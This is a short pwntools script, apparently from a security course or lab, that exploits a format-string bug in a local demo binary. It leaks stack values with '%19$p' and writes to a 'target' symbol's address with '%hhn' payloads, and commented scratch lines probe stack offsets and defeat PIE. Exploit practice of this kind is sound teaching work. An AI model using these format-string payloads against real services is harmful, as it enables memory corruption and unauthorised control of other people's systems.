from pwn import *

host = "6447.lol"
port = "4003"
local = "./format_demo"

# p = remote(host, port)
p = process(local)
# p.elf.symbols['target']

# context.log_level = "error"
# for i in range(40):
# 	p = process("./format_demo")
	
# 	p.sendline(b'B' * 3 + b'A' * 8 + f' %{i}$p'.encode())
# 	print(f'{i} ' + p.recvline().decode().strip())

# this defeats PIE
# p.elf.address = p.main_address - p.elf.symbols['main']
target = p64(p.elf.symbols['target'])

# gdb entrance to examine the <stack 30>
# ex = f'%{0x32}c%28$lln%{256 - 0x32 + 0x74}c%29$hhn'.ljust(80).encode() + p64(target + (target + 1))

# p.sendline('%19$p...AAAABBBB')

pause()
# p.sendline(b"%20cABCD%20$n..." + target)

p.sendline(b"%19$p".ljust(8) + target)
p.sendline(b"%19$hhn".ljust(8) + target)
p.interactive()


